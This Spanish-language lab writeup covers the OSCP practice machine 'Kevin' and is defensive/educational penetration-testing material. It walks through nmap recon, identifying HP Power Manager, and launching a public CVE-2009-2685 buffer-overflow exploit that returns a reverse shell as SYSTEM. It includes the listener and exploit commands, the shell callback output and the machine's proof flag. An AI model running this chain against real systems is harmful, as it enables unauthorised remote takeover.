# Máquina "Kevin" (Windows 7 Ultimate N) — Writeup (OSCP / PG)

**Objetivo:** 192.168.182.45 → 192.168.241.45 — Windows 7 Ultimate N Build 7600 (x86), host `KEVIN`, **workgroup** WORKGROUP (no es dominio)
**Atacante (Kali):** tun0 = 192.168.45.210

> Nota sobre la IP: el recon se hizo contra `192.168.182.45`, pero tras un revert la máquina quedó en `192.168.241.45` (la que se ve en `ipconfig` y contra la que se lanzó el exploit). Es el mismo host; cuidado con usar siempre la IP vigente.

Resumen de la cadena:
**Enumeración de puertos → servicio web "HP Power Manager" en el 80 → searchsploit del producto → exploit de buffer overflow (CVE-2009-2685) → shell directa como NT AUTHORITY\SYSTEM.**

> Es una máquina "directa": una única vulnerabilidad de una **aplicación de terceros** (no del SO) da SYSTEM, sin escalada posterior. Lo valioso aquí es **enumerar el software que corre en el puerto 80 e identificarlo como el vector**, en vez de fijarte solo en el SO.

---

## 1. Reconocimiento

```bash
# Todos los puertos TCP, rápido
sudo nmap -p- --min-rate=5000 -T4 -Pn -v 192.168.182.45

# Versiones + scripts por defecto sobre los abiertos
sudo nmap -p80,135,139,445,3389,3573,49152,49154,49155,49158,49159 -sCV -T4 -Pn 192.168.182.45

# UDP top 100
sudo nmap -sU --top-ports 100 -Pn 192.168.182.45
```

Puertos abiertos (TCP):

| Puerto | Servicio | Nota |
|--------|----------|------|
| **80** | GoAhead WebServer | **HP Power Manager** → el vector |
| 135 | msrpc | Windows RPC |
| 139 / 445 | netbios-ssn / microsoft-ds | SMB, signing disabled |
| 3389 | ms-wbt-server | RDP (NetBIOS/DNS name: KEVIN) |
| 3573 | tag-ups-1? | asociado al software de UPS/HP Power Manager |
| 49152-49159 | msrpc | puertos RPC dinámicos |

UDP: 137 (netbios-ns), 138, 500 (isakmp), 4500 (nat-t-ike).

Lo que decide el ataque está en el `-sCV` del puerto 80:
```
80/tcp open  http    GoAhead WebServer
|_http-server-header: GoAhead-Webs
|_http-title: HP Power Manager
|_Requested resource was http://192.168.182.45/index.asp
445/tcp open  microsoft-ds   Windows 7 Ultimate N 7600 (workgroup: WORKGROUP)
```

Datos que deciden el exploit:
- **HP Power Manager** corriendo en el puerto 80 → software de terceros, no un servicio nativo de Windows.
- **Windows 7 Ultimate N, x86** → confirma arquitectura 32-bit (importante para shellcode).
- **Workgroup** (no dominio) → el camino es una vuln de servicio/aplicación, no Active Directory.

---

## 2. Enumeración web

Confirmamos el producto con `whatweb` y `curl`:

```bash
whatweb http://192.168.182.45/
```
```
http://192.168.182.45/index.asp [200 OK] GoAhead-Webs, HTTPServer[GoAhead-Webs],
  PasswordField[Password], Title[HP Power Manager]
```

```bash
curl -sI http://192.168.182.45/
```
```
HTTP/1.0 302 Redirect
Server: GoAhead-Webs
Location: http://192.168.182.45/index.asp
```

El `/` redirige a `/index.asp`, un **login de HP Power Manager**. Lo importante aquí NO es intentar bruteforce del login: lo importante es el **nombre y versión del producto**, porque HP Power Manager tiene un buffer overflow público muy conocido.

> Pista OSCP: cuando el puerto 80 sirve un **producto comercial con nombre propio** (HP Power Manager, ManageEngine, etc.), el primer reflejo es `searchsploit <producto>`, no un fuzzing largo de directorios.

---

## 3. Identificar el exploit

```bash
searchsploit HP Power Manager
```
```
Hewlett-Packard (HP) Power Manager Administration - Remote Buffer Overflow (Metasploit)  | windows/remote/16785.rb
HP Power Manager Administration Power Manager Administration - Universal Buffer Overflow  | windows/remote/10099.py
HP Power Manager - 'formExportDataLogs' Remote Buffer Overflow (Metasploit)               | cgi/remote/18015.rb
```

Nos quedamos con el exploit **Universal Buffer Overflow** (10099.py), que no depende de Metasploit:

```bash
searchsploit -m 10099
```
```
Exploit: HP Power Manager Administration - Universal Buffer Overflow
URL: https://www.exploit-db.com/exploits/10099
Path: /usr/share/exploitdb/exploits/windows/remote/10099.py
Codes: CVE-2009-2685
Copied to: /home/mfsociety/Kevin/10099.py
```

### ¿Por qué funciona?

- **CVE-2009-2685** es un **buffer overflow en el panel de administración de HP Power Manager** (puerto 80). El servidor copia un parámetro del login (`Login`/`pass`) a un buffer de tamaño fijo en la pila sin validar la longitud.
- El exploit envía una petición POST con un buffer sobredimensionado que **sobrescribe la dirección de retorno (EIP)**, redirigiéndola a una shellcode incluida en el propio payload.
- La shellcode es una **reverse shell** que conecta de vuelta al atacante en el puerto 4444.
- Como el servicio HP Power Manager corre con privilegios **SYSTEM**, la shell que obtenemos ya es SYSTEM → **no hace falta escalada de privilegios**.
- Se llama "Universal" porque el offset y el gadget de retorno son estables para esa versión del producto, sin depender del SP/parche del SO.

**Antes de lanzar**, conviene abrir el exploit y verificar:
```bash
sed -n '1,40p' 10099.py     # revisar IP/puerto del callback y shellcode
```
En este caso la reverse shell apunta al puerto **4444** del atacante (ajustable dentro del script si la IP/puerto no coinciden con tu tun0).

---

## 4. Explotación

Primero levantamos el listener en Kali:

```bash
nc -nlvp 4444
```

Lanzamos el exploit contra la IP vigente de la máquina (tras el revert, `192.168.241.45`):

```bash
python3 10099.py 192.168.241.45
```
```
HP Power Manager Administration Universal Buffer Overflow Exploit
ryujin A-T offensive-security.com
[+] Sending evil buffer...
```

Y recibimos la shell directamente:

```
listening on [any] 4444 ...
connect to [192.168.45.210] from (UNKNOWN) [192.168.241.45] 49175
Microsoft Windows [Version 6.1.7600]
C:\Windows\system32>whoami
nt authority\system
```

**Primer intento SYSTEM, sin privesc.** El buffer overflow entrega la shell directamente con el token del servicio.

---

## 5. Post-explotación / Flags

Confirmamos contexto y recopilamos información:

```cmd
whoami
    nt authority\system

whoami /groups
    BUILTIN\Administrators        Alias   S-1-5-32-544   (Group owner)
    Mandatory Label\System Mandatory Level

systeminfo
    OS Name:     Microsoft Windows 7 Ultimate N
    OS Version:  6.1.7600 N/A Build 7600
    System Type: X86-based PC
    Processor:   x64 Family 25 ... AuthenticAMD (CPU x64, pero SO instalado como x86)
    Domain:      WORKGROUP

net user
    Administrator   Guest   kevin
```

> Detalle útil: `whoami` ya devuelve `nt authority\system` y el grupo es `BUILTIN\Administrators`, así que **cualquier enumeración de privesc es innecesaria**. `cmdkey /list` no tenía credenciales y `AlwaysInstallElevated` no estaba, confirmando que no había camino alternativo (ni hacía falta).

### Localizar la flag

Ojo con la ruta: en Windows 7 el escritorio del administrador **no** está en `C:\Windows\Users\...` sino en `C:\Users\Administrator\Desktop`. Varios intentos con la ruta equivocada fallaron (`The system cannot find the path specified`) antes de dar con la correcta:

```cmd
dir C:\Users\Administrator\Desktop
    12/13/2026  07:08 AM   34  proof.txt

type C:\Users\Administrator\Desktop\proof.txt
```

**proof.txt:**
```
7003e27a845a70b42bac559b9d0cc03d
```

(En esta máquina la flag es `proof.txt`; no existe `root.txt`.)

---

## 6. Chuleta rápida

```bash
# 1. Recon
sudo nmap -p- --min-rate=5000 -Pn -v <IP>
sudo nmap -p<abiertos> -sCV -Pn <IP>        # version + arquitectura
whatweb http://<IP>/                        # identificar el producto del puerto 80

# 2. Buscar exploit del PRODUCTO (no del SO)
searchsploit HP Power Manager
searchsploit -m 10099                        # CVE-2009-2685

# 3. (opcional) ajustar IP/puerto dentro del script
sed -n '1,40p' 10099.py

# 4. Listener + exploit
nc -nlvp 4444
python3 10099.py <IP>                         # shell directa como SYSTEM

# 5. Flag
type C:\Users\Administrator\Desktop\proof.txt
```

---

## 7. Lecciones clave

1. **El puerto 80 no siempre es "una web" genérica.** Cuando sirve un **producto con nombre propio** (HP Power Manager), el nombre del producto ES el vector: `searchsploit <producto>` antes de perder tiempo con el login o con gobuster.
2. **Software de terceros > SO.** La vuln no estaba en Windows 7, sino en una aplicación instalada. Enumera *qué corre* en cada puerto, no solo *qué SO* es.
3. **La arquitectura importa para los exploits binarios.** Aquí el SO es x86 (aunque la CPU sea x64); los exploits de buffer overflow dependen de offsets y shellcode acordes a la arquitectura.
4. **Lee el exploit antes de lanzarlo.** Verifica IP/puerto del callback y qué shellcode usa; de ahí sale a qué puerto levantar el `nc`.
5. **Si la shell ya es SYSTEM, no inventes privesc.** `whoami` + `whoami /groups` te dicen al instante si ya terminaste.
6. **Cuidado con las rutas de las flags en Windows 7:** el escritorio del admin es `C:\Users\Administrator\Desktop`, no `C:\Windows\Users\...`. Y confirma si la flag se llama `proof.txt` o `root.txt` antes de darla por perdida.
7. **Workgroup vs dominio:** sin Kerberos/LDAP (88/389), olvida ataques de AD y céntrate en vulns de servicio/aplicación.
